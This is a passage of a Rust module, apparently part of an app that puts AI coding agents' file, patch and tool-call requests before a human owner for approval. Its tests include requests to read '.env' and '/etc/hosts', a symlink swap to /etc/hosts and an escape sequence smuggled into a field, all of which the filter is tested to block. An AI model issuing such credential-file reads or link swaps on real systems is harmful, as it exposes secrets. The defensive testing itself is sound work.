//! S10: the owner's Allow / Decline for a folder chat (PR 2b; docs/stories/S10-work-folder.md, rules 4, 5, 8, 10).
//!
//! The folder process forwards three kinds of server request to the running turn (`codex::forwarded`); each one
//! comes here. A request becomes a card for the screen, or is answered at once:
//! - a scoped permission request (`item/permissions/requestApproval`): every path through rule 8's filter
//!   ([`Guard::grants`]), network dropped. Nothing left: the empty grant, no card.
//! - an apply_patch approval (`item/fileChange/requestApproval`): the paths and the real diff of the `fileChange`
//!   item with the same id, every path through the filter. No item, no diff or a refused path: declined, no card.
//! - an MCP tool-call prompt (form mode, `codex_approval_kind == "mcp_tool_call"`): server, tool and raw arguments.
//!
//! Each card has a nonce and its chat's turn; [`Approvals::answer`] takes it once. Answers are one-shot: a grant for
//! this turn only (`scope: "turn"`), `accept` or `decline`; never `session`, `acceptForSession` or an amendment.
//! "Allow for this chat" is kept here, never by Codex: a later request is answered without a card only when it matches
//! exactly, `(real path, access)` after the filter ran again, or `(server, tool, raw arguments)`. It lasts until the
//! chat is released or the app quits. A card nobody answers is declined after [`CARD_TIMEOUT`], and on Stop, release,
//! quit and the end of its turn.

use crate::engine::approval::{Answer, Change, Request, Responder};
use crate::workspace::{Access, Grant, Guard, Refused, MAX_ACTIVITY_TEXT};
use serde::Serialize;
use std::collections::{HashMap, HashSet};
use std::path::PathBuf;
use std::sync::{Arc, Mutex};
use std::time::Duration;

/// How long a card waits for the owner (rule 10); then it is declined
pub const CARD_TIMEOUT: Duration = Duration::from_secs(300);

/// The owner's answer to a card
#[derive(Debug, Clone, Copy, PartialEq, Eq, serde::Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Decision {
    Decline,
    /// Allow once
    Once,
    /// Allow for this chat
    Chat,
}

/// What a card asks. Every text is shown whole ([`NotShown`]); paths are real paths built by the app.
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(tag = "kind", rename_all = "camelCase")]
pub enum Ask {
    /// Exact files, each read or write, for this turn. A Claude write also shows what it puts in the file.
    Files {
        reason: Option<String>,
        paths: Vec<Grant>,
        #[serde(skip_serializing_if = "Option::is_none")]
        shown: Option<Shows>,
        /// A Claude chat asks about this file every time ("Allow for this chat" is not offered): `agents` for a file other
        /// agents read as instructions, `runs` for one that runs on its own
        #[serde(skip_serializing_if = "Option::is_none")]
        always: Option<&'static str>,
        #[serde(flatten)]
        seen: NotShown,
    },
    /// apply_patch on files outside the folder, with the diff Codex will write
    Patch {
        reason: Option<String>,
        paths: Vec<PathBuf>,
        diff: String,
        #[serde(flatten)]
        seen: NotShown,
    },
    /// One MCP tool call
    Mcp {
        server: String,
        tool: String,
        arguments: String,
        #[serde(flatten)]
        seen: NotShown,
    },
}

/// What a card could not show of its other texts (a reason, an MCP call, a Codex diff), so the screen says so: how many
/// characters are shown as `⟨U+XXXX⟩` ([`unseen`]), and what a cut at [`MAX_ACTIVITY_TEXT`] left out (0: nothing). Never silent.
#[derive(Debug, Clone, Default, Serialize)]
pub struct NotShown {
    #[serde(skip_serializing_if = "is_zero")]
    pub hidden: usize,
    #[serde(rename = "cutLines", skip_serializing_if = "is_zero")]
    pub cut_lines: usize,
    #[serde(rename = "cutBytes", skip_serializing_if = "is_zero")]
    pub cut_bytes: usize,
    /// Bytes of the card's texts taken so far: one [`MAX_ACTIVITY_TEXT`] budget for the whole card, not one per text
    #[serde(skip)]
    used: usize,
}

impl PartialEq for NotShown {
    fn eq(&self, o: &Self) -> bool {
        (self.hidden, self.cut_lines, self.cut_bytes) == (o.hidden, o.cut_lines, o.cut_bytes)
    }
}

fn is_zero(n: &usize) -> bool {
    *n == 0
}

/// What a reason, an MCP server name or a tool name may take of a card's budget, so each is read before the diff or arguments
const SMALL_TEXT: usize = 1024;

impl NotShown {
    /// `text` for a card: what is left of the card's one [`MAX_ACTIVITY_TEXT`] budget is taken, each [`unseen`] character is
    /// shown as a token; both are counted here (a card of 100 files cannot send 100 budgets over the IPC)
    fn text(&mut self, text: &str) -> String {
        self.text_to(text, MAX_ACTIVITY_TEXT)
    }

    /// [`Self::text`] that takes at most `cap` bytes: a reason, a server or a tool name, so a big diff cannot leave them nothing,
    /// and they cannot leave the diff nothing
    fn text_to(&mut self, text: &str, cap: usize) -> String {
        let mut end = text.len().min(cap).min(MAX_ACTIVITY_TEXT - self.used);
        while !text.is_char_boundary(end) {
            end -= 1;
        }
        self.used += end;
        let (out, hidden) = shown(&text[..end]);
        self.hidden += hidden;
        self.cut_bytes += text.len() - end;
        self.cut_lines += text[end..].lines().count();
        out
    }
}

/// One text of a Claude write, for a card: the text as written (a character the screen would not show is shown as
/// `⟨U+XXXX⟩`, counted in `hidden`; nothing is dropped), cut at [`SHOWN_LINES`] lines or [`SHOWN_BYTES`] bytes, whichever comes
/// first. What the cut left out is counted, so the screen says so (never cut silently).
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Part {
    pub text: String,
    /// The lines and bytes of the whole text, as written
    pub lines: usize,
    pub bytes: usize,
    /// The lines and bytes left out (0: nothing was cut)
    #[serde(rename = "cutLines")]
    pub cut_lines: usize,
    #[serde(rename = "cutBytes")]
    pub cut_bytes: usize,
    /// How many characters the screen would not show (controls, bidi, zero-width, tag characters) are shown as `⟨U+XXXX⟩`
    pub hidden: usize,
}

/// A character the screen shows as nothing, or that changes how text reads: controls other than newline and tab, bidi
/// controls, zero-width and format characters, line and paragraph separators, Unicode tag characters, and variation
/// selectors (they hide data after any letter). The one place a variation selector is plain: U+FE0E or U+FE0F right after
/// an emoji (`❤️`), or U+FE0F between a keycap base and U+20E3 (`1️⃣`); and a zero-width joiner between two ZWJ bases (`👨‍👩‍👧`,
/// [`joins`]). `after` is the character before `c`, `next` the one after, `joined` says that what shows before `c` is a ZWJ base.
fn unseen(c: char, after: Option<char>, next: Option<char>, joined: bool) -> bool {
    match c {
        '\n' | '\t' => false,
        c if c.is_control() => true,
        '\u{200D}' => !(joined && next.is_some_and(joins)),
        '\u{FE0E}' | '\u{FE0F}' => match after {
            Some('0'..='9' | '#' | '*') => !(c == '\u{FE0F}' && next == Some('\u{20E3}')),
            Some(a) => !emoji(a),
            None => true,
        },
        '\u{FE00}'..='\u{FE0D}' => true,
        '\u{AD}' | '\u{34F}' | '\u{61C}' | '\u{115F}' | '\u{1160}' | '\u{17B4}' | '\u{17B5}' | '\u{3164}' | '\u{FEFF}' | '\u{FFA0}' | '\u{1D159}' => true,
        '\u{180B}'..='\u{180F}' | '\u{600}'..='\u{605}' | '\u{6DD}' | '\u{70F}' | '\u{8E2}' | '\u{200B}'..='\u{200F}' | '\u{2028}' | '\u{2029}' | '\u{202A}'..='\u{202E}' | '\u{2060}'..='\u{206F}' | '\u{FFF9}'..='\u{FFFB}' | '\u{1BCA0}'..='\u{1BCA3}' | '\u{1D173}'..='\u{1D17A}' | '\u{E0000}'..='\u{E007F}' | '\u{E0100}'..='\u{E01EF}' => true,
        _ => false,
    }
}

/// A character an emoji style selector may follow (`❤`, `☺`, `™`, `🙂`). Not a table of every emoji: one that is missing is
/// shown as a token, never hidden. (The keycap bases `0-9 # *` are not here: see [`unseen`].)
fn emoji(c: char) -> bool {
    matches!(c, '\u{A9}' | '\u{AE}' | '\u{203C}' | '\u{2049}' | '\u{2122}' | '\u{2139}' | '\u{2194}'..='\u{21AA}' | '\u{231A}'..='\u{23FF}' | '\u{24C2}' | '\u{25AA}'..='\u{25FE}' | '\u{2600}'..='\u{27BF}' | '\u{2934}' | '\u{2935}' | '\u{2B05}'..='\u{2B55}' | '\u{3030}' | '\u{303D}' | '\u{3297}' | '\u{3299}' | '\u{1F000}'..='\u{1FAFF}')
}

/// A character a zero-width joiner may join: the pictographs and symbols of the emoji sequences (a narrower set than [`emoji`]:
/// no `©`, `™`, arrows or `‼`)
fn joins(c: char) -> bool {
    matches!(c, '\u{1F000}'..='\u{1FAFF}' | '\u{2600}'..='\u{27BF}' | '\u{2B1B}' | '\u{2B1C}')
}

/// The three flags that are a black flag and tag characters: England, Scotland, Wales (`🏴` + tags + U+E007F), exactly
const TAG_FLAGS: [&str; 3] = ["\u{1F3F4}\u{E0067}\u{E0062}\u{E0065}\u{E006E}\u{E0067}\u{E007F}", "\u{1F3F4}\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F}", "\u{1F3F4}\u{E0067}\u{E0062}\u{E0077}\u{E006C}\u{E0073}\u{E007F}"];

/// `text` with each [`unseen`] character shown as `⟨U+XXXX⟩`, and how many there were. A tag flag of [`TAG_FLAGS`] is plain, whole.
fn shown(text: &str) -> (String, usize) {
    let mut out = String::with_capacity(text.len());
    let mut hidden = 0;
    let mut after = None;
    let mut joined = false; // what shows before the next character is a ZWJ base (a plain style selector keeps it)
    let mut rest = text;
    while let Some(c) = rest.chars().next() {
        if let Some(flag) = TAG_FLAGS.iter().copied().find(|f| rest.starts_with(f)) {
            out.push_str(flag);
            (after, joined, rest) = (Some('\u{E007F}'), false, &rest[flag.len()..]);
            continue;
        }
        rest = &rest[c.len_utf8()..];
        if unseen(c, after, rest.chars().next(), joined) {
            hidden += 1;
            out.push_str(&format!("⟨U+{:04X}⟩", c as u32));
            joined = false;
        } else {
            out.push(c);
            joined = joins(c) || (joined && matches!(c, '\u{FE0E}' | '\u{FE0F}'));
        }
        after = Some(c);
    }
    (out, hidden)
}

/// What a Claude write puts in its file, for a card
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Shows {
    /// The text an Edit takes out (none for a Write)
    #[serde(skip_serializing_if = "Option::is_none")]
    pub old: Option<Part>,
    pub new: Part,
    /// An Edit that replaces every place the old text appears
    pub all: bool,
}

const SHOWN_LINES: usize = 200;
const SHOWN_BYTES: usize = 16 * 1024;

impl Part {
    fn of(text: &str) -> Self {
        let mut end = 0;
        for (n, line) in text.split_inclusive('\n').enumerate() {
            if n >= SHOWN_LINES {
                break;
            }
            if end + line.len() > SHOWN_BYTES {
                let mut at = SHOWN_BYTES - end;
                while !line.is_char_boundary(at) {
                    at -= 1;
                }
                end += at;
                break;
            }
            end += line.len();
        }
        let (lines, bytes) = (text.lines().count(), text.len());
        let (text_shown, hidden) = shown(&text[..end]);
        Self { text: text_shown, lines, bytes, cut_lines: lines - text[..end].lines().count(), cut_bytes: bytes - end, hidden }
    }
}

impl Shows {
    fn of(shown: &crate::engine::approval::Shown) -> Self {
        Self { old: shown.old.as_deref().map(Part::of), new: Part::of(&shown.new), all: shown.all }
    }
}

/// A card for the screen (`chat://approval`)
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct Card {
    pub chat: String,
    /// The `chat_send` turn it belongs to
    pub turn: u64,
    pub nonce: String,
    #[serde(flatten)]
    pub ask: Ask,
    #[serde(rename = "expiresInMs")]
    pub expires_in_ms: u64,
}

/// What became of a request
#[derive(Debug, PartialEq)]
pub enum Outcome {
    /// Answered now, with no card: declined, nothing left after the filter, or allowed for this chat
    Answered,
    /// Declined now, with no card, as rule 3 refused every path it asked for: these, with why (S10 PR 4: the screen
    /// shows a Blocked line for each)
    Blocked(Vec<Refused>),
    /// Waits for the owner
    Card(Card),
}

/// What an Allow really granted after the filter ran again at the answer (Tester #76: the screen says this, not the
/// button pressed). A decline is `None`.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Granted {
    /// Everything the card showed
    All,
    /// Only some of its paths: the others no longer pass
    Part,
    /// Nothing: no path passes any more, so it was declined
    None,
}

/// Why a card closed without an answer from the owner (`chat://approval-closed`)
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Closed {
    Timeout,
    Stopped,
    /// Its turn ended (Codex no longer waits for it)
    Ended,
    Released,
    /// The app closed
    Quit,
}

impl Closed {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Timeout => "timeout",
            Self::Stopped => "stopped",
            Self::Ended => "ended",
            Self::Released => "released",
            Self::Quit => "quit",
        }
    }
}

/// What a waiting card needs to answer, and to remember for "Allow for this chat"
enum Asked {
    Files(Vec<Grant>),
    Patch(Vec<PathBuf>),
    /// `(server, tool, raw arguments)`
    Mcp(String, String, String),
}

struct Pending {
    /// The `chat_send` turn
    label: u64,
    asked: Asked,
    /// Answers Codex's request, once
    responder: Responder,
    /// Dropped with the card (answered or closed): its timer thread wakes at once and ends (Tester #75)
    _timer: std::sync::mpsc::Sender<()>,
}

impl Pending {
    fn decline(self) {
        self.responder.answer(Answer::No);
    }
}

#[derive(Default)]
struct State {
    pending: HashMap<String, Pending>,
    /// "Allow for this chat": exact `(real path, access)`; an apply_patch path counts as a write
    files: HashSet<Grant>,
    /// "Allow for this chat": exact `(server, tool, raw arguments)`
    tools: HashSet<(String, String, String)>,
    /// Turns up to this label were stopped: their requests are declined, with no card (Security #75: decided under
    /// the same lock a card is made under, so no card comes after a Stop)
    stopped_upto: u64,
}

/// Where a request came from: the chat's filter, its running turn, and the `fileChange` items that turn has shown
pub struct Context<'a> {
    pub guard: &'a Guard,
    /// The `chat_send` turn
    pub label: u64,
    pub items: &'a HashMap<String, Vec<Change>>,
}

type OnClosed = Box<dyn Fn(&str, u64, Closed) + Send + Sync>;

/// One folder chat's cards and "Allow for this chat"
pub struct Approvals {
    chat: String,
    timeout: Duration,
    /// S17 (Claude folder chats): a file other agents or tools read or run on their own ([`asks_every_time`]) is asked
    /// every time and never remembered by "Allow for this chat"
    ask_instructions: bool,
    state: Mutex<State>,
    /// Told when a card closes without the owner's answer: `(nonce, turn, why)`
    on_closed: OnClosed,
    /// Card timer threads still running (tests)
    #[cfg(test)]
    timers: Arc<std::sync::atomic::AtomicUsize>,
}

/// A new card nonce: 128 random bits from the system, as hex; `None` if the system gives none (then the request is
/// declined)
pub(crate) fn nonce() -> Option<String> {
    use std::io::Read;
    let mut bytes = [0u8; 16];
    std::fs::File::open("/dev/urandom").and_then(|mut f| f.read_exact(&mut bytes)).ok()?;
    Some(bytes.iter().map(|b| format!("{b:02x}")).collect())
}

/// A file that other agents or tools read or run on their own: an instruction file (`AGENTS.md`, `CLAUDE.md`, and their
/// local and override forms), `.envrc`, or anything inside `.vscode/`, `.github/` or `.husky/` (S21 M3: the one list in
/// `guard`, [`write_protected`], which a command may not write either). Compared as macOS compares names
/// (`guard::fold`: no case, `ſ` is `s`).
pub(crate) fn asks_every_time(path: &std::path::Path) -> bool {
    super::guard::write_protected(path)
}

fn text(v: &Option<String>, seen: &mut NotShown) -> Option<String> {
    v.as_deref().map(|s| seen.text_to(s, SMALL_TEXT)).filter(|s| !s.is_empty())
}

impl Approvals {
    pub fn new(chat: &str, timeout: Duration, on_closed: impl Fn(&str, u64, Closed) + Send + Sync + 'static) -> Arc<Self> {
        Self::build(chat, timeout, false, on_closed)
    }

    /// [`Approvals::new`] for a Claude folder chat: those files are always asked (see `ask_instructions`)
    pub fn new_asking_for_instructions(chat: &str, timeout: Duration, on_closed: impl Fn(&str, u64, Closed) + Send + Sync + 'static) -> Arc<Self> {
        Self::build(chat, timeout, true, on_closed)
    }

    fn build(chat: &str, timeout: Duration, ask_instructions: bool, on_closed: impl Fn(&str, u64, Closed) + Send + Sync + 'static) -> Arc<Self> {
        Arc::new(Self {
            chat: chat.to_owned(),
            timeout,
            ask_instructions,
            state: Mutex::default(),
            on_closed: Box::new(on_closed),
            #[cfg(test)]
            timers: Arc::default(),
        })
    }

    /// The chat these cards are of
    pub(crate) fn chat(&self) -> &str {
        &self.chat
    }

    /// A forwarded request of the running turn, and the way to answer it: answered now, or a card (its timer starts now).
    /// `on_card` gets the card while the lock is held, so a Stop or close that comes next closes it after the screen was
    /// told of it.
    pub fn request(self: &Arc<Self>, request: &Request, responder: Responder, cx: Context<'_>, on_card: impl FnOnce(&Card)) -> Outcome {
        let mut st = self.state.lock().unwrap();
        if cx.label <= st.stopped_upto {
            responder.answer(Answer::No); // its turn was stopped: no card, no "Allow for this chat"
            return Outcome::Answered;
        }
        let (asked, ask) = match request {
            Request::Permissions { reason, entries, shown } => {
                let (grants, refused) = cx.guard.sort(entries);
                if grants.is_empty() || grants.iter().all(|g| st.files.contains(g) && !self.never_remembered(g)) {
                    responder.answer(Answer::Grant(grants.clone())); // nothing left, or every path allowed for this chat
                    return if grants.is_empty() && !refused.is_empty() { Outcome::Blocked(refused) } else { Outcome::Answered };
                }
                let mut seen = NotShown::default();
                (Asked::Files(grants.clone()), Ask::Files { reason: text(reason, &mut seen), always: self.always(&grants), paths: grants, shown: shown.as_ref().map(Shows::of), seen })
            }
            Request::Patch { reason, item_id } => {
                let changes = item_id.as_deref().and_then(|i| cx.items.get(i));
                let paths = changes.and_then(|c| cx.guard.patch(c));
                let mut seen = NotShown::default();
                let reason = text(reason, &mut seen);
                let diff: String = changes.map_or(String::new(), |c| c.iter().filter_map(|c| c.diff.as_deref()).map(|d| seen.text(d)).filter(|d| !d.is_empty()).collect::<Vec<_>>().join("\n"));
                let Some(paths) = paths.filter(|_| !diff.trim().is_empty()) else {
                    responder.answer(Answer::No); // no item, no diff or a refused path: no blind Allow
                    let refused = changes.map_or(vec![], |c| cx.guard.refused_patch(c));
                    return if refused.is_empty() { Outcome::Answered } else { Outcome::Blocked(refused) };
                };
                if paths.iter().all(|path| st.files.contains(&Grant { path: path.clone(), access: Access::Write })) {
                    responder.answer(Answer::Yes);
                    return Outcome::Answered;
                }
                (Asked::Patch(paths.clone()), Ask::Patch { reason, paths, diff, seen })
            }
            Request::Tool { server, tool, arguments } => {
                let (Some(server), Some(tool)) = (server, tool) else {
                    responder.answer(Answer::No);
                    return Outcome::Answered;
                };
                let key = (server.clone(), tool.clone(), arguments.clone());
                if st.tools.contains(&key) {
                    responder.answer(Answer::Yes);
                    return Outcome::Answered;
                }
                let mut seen = NotShown::default();
                (Asked::Mcp(key.0, key.1, key.2), Ask::Mcp { server: seen.text_to(server, SMALL_TEXT), tool: seen.text_to(tool, SMALL_TEXT), arguments: seen.text(arguments), seen })
            }
            Request::Other => {
                responder.answer(Answer::No);
                return Outcome::Answered;
            }
        };
        let Some(nonce) = nonce() else {
            responder.answer(Answer::No);
            return Outcome::Answered;
        };
        let (timer, ended) = std::sync::mpsc::channel::<()>();
        st.pending.insert(nonce.clone(), Pending { label: cx.label, asked, responder, _timer: timer });
        let expires_in_ms = u64::try_from(self.timeout.as_millis()).unwrap_or(u64::MAX);
        let card = Card { chat: self.chat.clone(), turn: cx.label, nonce: nonce.clone(), ask, expires_in_ms };
        on_card(&card);
        drop(st);
        let (weak, timer_nonce, timeout) = (Arc::downgrade(self), nonce.clone(), self.timeout);
        #[cfg(test)]
        let running = {
            self.timers.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            self.timers.clone()
        };
        std::thread::spawn(move || {
            // the card's end drops the sender: this wakes at once; only a full wait closes the card
            if ended.recv_timeout(timeout) == Err(std::sync::mpsc::RecvTimeoutError::Timeout)
                && let Some(approvals) = weak.upgrade()
            {
                approvals.close(&timer_nonce, Closed::Timeout);
            }
            #[cfg(test)]
            running.fetch_sub(1, std::sync::atomic::Ordering::SeqCst);
        });
        Outcome::Card(card)
    }

    /// The owner's answer to the card `nonce` of turn `label`; `false` when no such card waits (answered, closed, or
    /// another turn's). Allowed files go through the filter again: one that no longer passes is not granted.
    pub fn answer(&self, nonce: &str, label: u64, decision: Decision, guard: &Guard) -> bool {
        self.answer_granted(nonce, label, decision, guard).is_some()
    }

    /// [`Approvals::answer`], saying what was granted: `None` when no card waits (`Some(None)` for a decline)
    pub fn answer_granted(&self, nonce: &str, label: u64, decision: Decision, guard: &Guard) -> Option<Option<Granted>> {
        let mut st = self.state.lock().unwrap();
        if st.pending.get(nonce).is_none_or(|p| p.label != label) {
            return None;
        }
        let pending = st.pending.remove(nonce).expect("checked above");
        if decision == Decision::Decline {
            drop(st);
            pending.decline();
            return Some(None);
        }
        let (result, granted) = match &pending.asked {
            Asked::Files(grants) => {
                let still: Vec<Grant> = grants.iter().filter(|g| guard.path(&g.path.to_string_lossy(), g.access).as_ref() == Some(*g)).cloned().collect();
                if decision == Decision::Chat {
                    st.files.extend(still.iter().filter(|g| !self.never_remembered(g)).cloned());
                }
                let granted = if still.is_empty() { Granted::None } else if still.len() < grants.len() { Granted::Part } else { Granted::All };
                (Answer::Grant(still), granted)
            }
            Asked::Patch(paths) => {
                if !guard.still_writable(paths) {
                    (Answer::No, Granted::None)
                } else {
                    if decision == Decision::Chat {
                        st.files.extend(paths.iter().map(|path| Grant { path: path.clone(), access: Access::Write }));
                    }
                    (Answer::Yes, Granted::All)
                }
            }
            Asked::Mcp(server, tool, arguments) => {
                if decision == Decision::Chat {
                    st.tools.insert((server.clone(), tool.clone(), arguments.clone()));
                }
                (Answer::Yes, Granted::All)
            }
        };
        drop(st);
        pending.responder.answer(result);
        Some(Some(granted))
    }

    /// Why a card of these grants is asked every time (`None`: "Allow for this chat" is offered)
    fn always(&self, grants: &[Grant]) -> Option<&'static str> {
        grants.iter().find(|g| self.never_remembered(g)).map(|g| {
            let last = g.path.file_name().map(|n| super::guard::fold(&n.to_string_lossy())).unwrap_or_default();
            if ["agents.md", "claude.md", "claude.local.md", "agents.override.md"].contains(&last.as_str()) { "agents" } else { "runs" }
        })
    }

    /// True for a write of a file that is asked every time, in a chat that never remembers those
    fn never_remembered(&self, grant: &Grant) -> bool {
        self.ask_instructions && grant.access == Access::Write && asks_every_time(&grant.path)
    }

    /// Declines one waiting card (its timer)
    fn close(&self, nonce: &str, why: Closed) {
        let pending = self.state.lock().unwrap().pending.remove(nonce);
        if let Some(p) = pending {
            let label = p.label;
            p.decline();
            (self.on_closed)(nonce, label, why);
        }
    }

    /// Stop of turn `label`: its waiting cards (and any older turn's) are declined, and every later request of it
    /// is declined with no card. A newer turn's cards stay (a late Stop of an older turn).
    pub fn stop(&self, label: u64) {
        let stopped: Vec<(String, Pending)> = {
            let mut st = self.state.lock().unwrap();
            st.stopped_upto = st.stopped_upto.max(label);
            let nonces: Vec<String> = st.pending.iter().filter(|(_, p)| p.label <= label).map(|(n, _)| n.clone()).collect();
            nonces.into_iter().filter_map(|n| st.pending.remove(&n).map(|p| (n, p))).collect()
        };
        for (nonce, p) in stopped {
            let label = p.label;
            p.decline();
            (self.on_closed)(&nonce, label, Closed::Stopped);
        }
    }

    /// Declines every waiting card (release, quit)
    pub fn close_all(&self, why: Closed) {
        let pending: Vec<(String, Pending)> = self.state.lock().unwrap().pending.drain().collect();
        for (nonce, p) in pending {
            let label = p.label;
            p.decline();
            (self.on_closed)(&nonce, label, why);
        }
    }

    /// Declines the cards of turn `label`, which has ended
    pub fn end_turn(&self, label: u64) {
        let ended: Vec<String> = self.state.lock().unwrap().pending.iter().filter(|(_, p)| p.label == label).map(|(n, _)| n.clone()).collect();
        for nonce in ended {
            self.close(&nonce, Closed::Ended);
        }
    }

    /// Forgets "Allow for this chat" (release, quit)
    pub fn forget(&self) {
        let mut st = self.state.lock().unwrap();
        st.files.clear();
        st.tools.clear();
    }

    /// How many cards wait
    pub fn waiting(&self) -> usize {
        self.state.lock().unwrap().pending.len()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::codex::grant_answer;
    use crate::workspace::Workspace;
    use serde_json::{json, Value};
    use std::path::Path;

    /// A temp root with a work folder `project` (removed on drop), and its workspace's filter
    struct Root(PathBuf, Workspace);
    impl Root {
        fn new() -> Self {
            static N: std::sync::atomic::AtomicU32 = std::sync::atomic::AtomicU32::new(0);
            let n = N.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            let p = std::env::temp_dir().join(format!("aw-approvals-{}-{n}", std::process::id()));
            std::fs::create_dir_all(p.join("project")).unwrap();
            let p = std::fs::canonicalize(p).unwrap();
            let ws = Workspace::for_tests("unused", &p);
            Self(p, ws)
        }
        fn file(&self, name: &str) -> PathBuf {
            self.0.join("project").join(name)
        }
        fn guard(&self) -> &Guard {
            self.1.guard()
        }
    }
    impl Drop for Root {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    type Kept = Arc<Mutex<Vec<(Value, Value)>>>;
    type Seen = Arc<Mutex<Vec<(String, u64, Closed)>>>;

    fn approvals(timeout: Duration) -> (Arc<Approvals>, Seen) {
        let seen: Seen = Arc::default();
        let s = seen.clone();
        (Approvals::new("chat-1", timeout, move |n, t, why| s.lock().unwrap().push((n.to_owned(), t, why))), seen)
    }

    fn ask(a: &Arc<Approvals>, root: &Root, msg: Value, items: &HashMap<String, Value>) -> (Outcome, Kept) {
        ask_in(a, root, msg, items, 1)
    }

    /// [`ask`] for the turn `label`
    fn ask_in(a: &Arc<Approvals>, root: &Root, msg: Value, items: &HashMap<String, Value>, label: u64) -> (Outcome, Kept) {
        let (reply, kept) = crate::codex::Replier::kept();
        let (request, responder) = crate::codex::server_request(&msg, reply);
        let items: HashMap<String, Vec<Change>> = items.iter().map(|(id, item)| (id.clone(), crate::codex::changes_of(&item["changes"]))).collect();
        (a.request(&request, responder, Context { guard: root.guard(), label, items: &items }, |_| {}), kept)
    }

    fn files(id: u64, paths: &[(&Path, &str)]) -> Value {
        let entries: Vec<Value> = paths.iter().map(|(p, a)| json!({ "path": { "type": "path", "path": p }, "access": a })).collect();
        json!({ "id": id, "method": "item/permissions/requestApproval", "params": { "threadId": "t", "turnId": "u1", "itemId": "e", "cwd": "/",
            "reason": "need \u{1b}[31mit", "permissions": { "network": { "enabled": true }, "fileSystem": { "entries": entries } } } })
    }

    fn tool(id: u64, args: Value) -> Value {
        json!({ "id": id, "method": "mcpServer/elicitation/request", "params": { "threadId": "t", "turnId": "u1", "serverName": "demo", "mode": "form",
            "message": "Allow?", "requestedSchema": {}, "_meta": { "codex_approval_kind": "mcp_tool_call", "tool_name": "echo", "tool_params": args } } })
    }

    fn card(outcome: Outcome) -> Card {
        match outcome {
            Outcome::Card(card) => card,
            other => panic!("expected a card, got {other:?}"),
        }
    }

    fn only(kept: &Kept) -> Value {
        let kept = kept.lock().unwrap();
        assert_eq!(kept.len(), 1, "{kept:?}");
        kept[0].1.clone()
    }

    #[test]
    fn a_file_card_shows_only_what_passed_the_filter_and_allow_once_grants_it_for_the_turn() {
        let root = Root::new();
        let (a, _) = approvals(CARD_TIMEOUT);
        let (out, env) = (root.file("out.txt"), root.file(".env"));
        let (outcome, kept) = ask(&a, &root, files(7, &[(&out, "write"), (&env, "read"), (Path::new("/etc/hosts"), "read")]), &HashMap::new());
        let c = card(outcome);
        assert_eq!(c.ask, Ask::Files { reason: Some("need ⟨U+001B⟩[31mit".into()), paths: vec![Grant { path: out.clone(), access: Access::Write }], shown: None, always: None, seen: NotShown { hidden: 1, ..NotShown::default() } }, "the reason shows the escape as a token");
        assert_eq!((c.chat.as_str(), c.turn, c.nonce.len(), c.expires_in_ms), ("chat-1", 1, 32, 300_000));
        assert!(kept.lock().unwrap().is_empty(), "nothing answered before the owner");
        assert!(a.answer(&c.nonce, 1, Decision::Once, root.guard()));
        let answer = only(&kept);
        assert_eq!(answer, grant_answer(&[Grant { path: out.clone(), access: Access::Write }]));
        assert_eq!(answer["scope"], "turn");
        assert!(answer["permissions"].get("network").is_none(), "network is never granted");
        assert!(!a.answer(&c.nonce, 1, Decision::Once, root.guard()), "taken once");
        // allow once is not remembered: the same ask shows a card again
        assert!(matches!(ask(&a, &root, files(8, &[(&out, "write")]), &HashMap::new()).0, Outcome::Card(_)));
    }

    #[test]
    fn allow_for_this_chat_answers_only_an_exact_match_after_the_filter() {
        let root = Root::new();
        let (a, _) = approvals(CARD_TIMEOUT);
        let out = root.file("out.txt");
        let (outcome, kept) = ask(&a, &root, files(1, &[(&out, "write")]), &HashMap::new());
        assert!(a.answer(&card(outcome).nonce, 1, Decision::Chat, root.guard()));
        assert_eq!(only(&kept)["permissions"]["fileSystem"]["write"], json!([out]));
        let (again, kept) = ask(&a, &root, files(2, &[(&out, "write")]), &HashMap::new());
        assert_eq!(again, Outcome::Answered, "the same (path, access): no card");
        assert_eq!(only(&kept), grant_answer(&[Grant { path: out.clone(), access: Access::Write }]));
        // another access, another file, or the file swapped for a link: a card again, or nothing at all
        assert!(matches!(ask(&a, &root, files(3, &[(&out, "read")]), &HashMap::new()).0, Outcome::Card(_)));
        assert!(matches!(ask(&a, &root, files(4, &[(&root.file("b.txt"), "write")]), &HashMap::new()).0, Outcome::Card(_)));
        std::os::unix::fs::symlink("/etc/hosts", &out).unwrap();
        let (swapped, kept) = ask(&a, &root, files(5, &[(&out, "write")]), &HashMap::new());
        assert_eq!(swapped, Outcome::Blocked(vec![Refused { path: out.to_string_lossy().into(), access: Access::Write, why: "link" }]));
        assert_eq!(only(&kept), grant_answer(&[]), "the filter runs again: a link is never granted");
        a.forget();
        std::fs::remove_file(&out).unwrap();
        assert!(matches!(ask(&a, &root, files(6, &[(&out, "write")]), &HashMap::new()).0, Outcome::Card(_)), "forgotten on release");
    }

    #[test]
    fn a_claude_folder_chat_asks_every_time_for_a_file_others_read_or_run() {
        let root = Root::new();
        let a = Approvals::new_asking_for_instructions("chat-1", CARD_TIMEOUT, |_, _, _| {});
        for dir in [".husky", ".github/workflows", ".vscode", ".VSCODE", ".vſcode"] {
            // the variants are their own folders on a case-sensitive disk (CI)
            std::fs::create_dir_all(root.file(dir)).unwrap();
        }
        for name in ["AGENTS.md", "claude.md", "CLAUDE.local.md", "AGENTſ.md", "agentſ.override.md", "Agents.Override.md", ".envrc", ".husky/pre-commit", ".github/workflows/ci.yml", ".VSCODE/tasks.json", ".vſcode/taſks.json"] {
            let f = root.file(name);
            let (first, _) = ask(&a, &root, files(1, &[(&f, "write")]), &HashMap::new());
            assert!(a.answer(&card(first).nonce, 1, Decision::Chat, root.guard()));
            let (again, _) = ask(&a, &root, files(2, &[(&f, "write")]), &HashMap::new());
